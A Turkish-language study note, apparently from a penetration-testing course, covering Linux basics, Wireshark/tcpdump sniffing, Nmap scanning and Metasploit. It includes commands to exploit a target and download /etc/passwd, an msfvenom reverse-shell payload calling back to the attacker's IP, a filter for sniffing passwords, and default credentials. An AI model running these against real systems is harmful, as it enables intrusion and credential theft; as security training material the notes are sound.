# Hafta 3 — Linux, Ağ Trafiği Analizi, Nmap ve Metasploit

En çok pratik yaptığım haftaydı: bir sızma testinin adımlarını gerçek araçlarla deneyimledim — keşiften istismara. (Gerçek hedef/flag yerine `HEDEF` ve `KENDI_IP`.)

## 1. Linux Temelleri
Dosya sistemi: `/` (kök), `/home`, `/etc`, `/root`. Temel komutlar ve izinler:
```bash
ls -la            # gizli dosyalar dahil listele (. ile başlayanlar)
pwd; cd /etc; cat /etc/passwd
grep "root" /etc/passwd
find / -name "*.conf" 2>/dev/null
chmod +x script.sh      # çalıştırma izni
whoami; id; hostname; uname -a
```
Kali Linux = sızma testi araçları hazır gelen Debian tabanlı dağıtım.

## 2. Ağ Trafiği Analizi (Wireshark / tcpdump)
Şifresiz protokoller (FTP, Telnet, HTTP, SMTP) kullanıcı adı/parolayı **açık metin** taşır.
```bash
# tcpdump ile komut satırından yakalama
tcpdump -i eth0 -w capture.pcap
tcpdump -i eth0 port 80 -A        # HTTP içeriğini ASCII göster
# tshark
tshark -r capture.pcap -Y "http.request"
```
Wireshark filtreleri ve teknikleri:
```
http                      # sadece HTTP
tcp.port == 80
ip.addr == 10.0.0.5
tcp contains "password"   # içinde parola geçen paketler
# Sağ tık -> Follow -> TCP Stream  (oturumun tamamını oku)
# File -> Export Objects -> HTTP   (aktarılan dosyaları çıkar)
```

## 3. Nmap — Ağ Tarama
```bash
nmap -sV -p- -T4 HEDEF        # tüm portlar + servis/sürüm tespiti
nmap --top-ports 100 HEDEF    # en yaygın 100 port (hızlı)
nmap -sC -sV HEDEF            # varsayılan scriptler + sürüm
nmap -sV -p 21,22,80 HEDEF    # belirli portlar
```
- `-sV` servis/sürüm · `-p-` tüm portlar (1–65535) · `-T4` hız · `-sC` varsayılan NSE scriptleri.
- 🎯 Parametreler **küçük harf**: `-sV` doğru, `-Sv` hata verir.

## 4. Metasploit Framework
Modüller: **Exploit** (açığı tetikler) · **Payload** (sonrasında çalışan kod) · **Auxiliary** (tarama/destek) · **Meterpreter** (gelişmiş, bellekte çalışan payload).
```bash
msfconsole
search <servis veya CVE>
use exploit/<yol>
show options
set RHOSTS HEDEF        # hedef IP
set LHOST KENDI_IP      # kendi IP'n (geri bağlantı için)
set LPORT 4444
check                   # hedef gerçekten savunmasız mı?
exploit                 # ya da: run
# Oturum (Meterpreter) alındıktan sonra:
getuid; sysinfo; shell; download /etc/passwd
```
Payload üretme:
```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=KENDI_IP LPORT=4444 -f elf -o payload.elf
```
- **Bind shell** (hedef port açar, sen bağlanırsın) vs **Reverse shell** (hedef **sana** geri bağlanır — güvenlik duvarını aşar).

## Uygulama — Alıştırmalar
- **Wireshark:** şifresiz protokollerde kullanıcı adı/parola yakalama.
- **Nmap:** gerçek hedefi tarayıp servis/sürüm çıkarma.
- **Metasploit:** bilinen bir servis açığını (RCE) istismar edip oturum alma.
- **Arrow (Telnet):** açık Telnet bulma → zayıf/varsayılan kimlikle giriş → keşif.

## Önemli Çıkarımlar
- **Reverse shell** neden çalışır: hedefin güvenlik duvarı *gelen* bağlantıyı engellese bile, hedef *bize* bağlandığı için geçer → bu yüzden `LHOST = kendi IP'n`.
- Varsayılan parolalar (`root:root`, `admin:admin`) hâlâ en büyük açıklardan.
- Telnet şifresiz → yerine SSH. Ayrıntı önemli: komut harfleri küçük/büyük duyarlı.

## Durum
Hafta 3 tamamlandı — Linux, Trafik Analizi, Nmap, Metasploit.
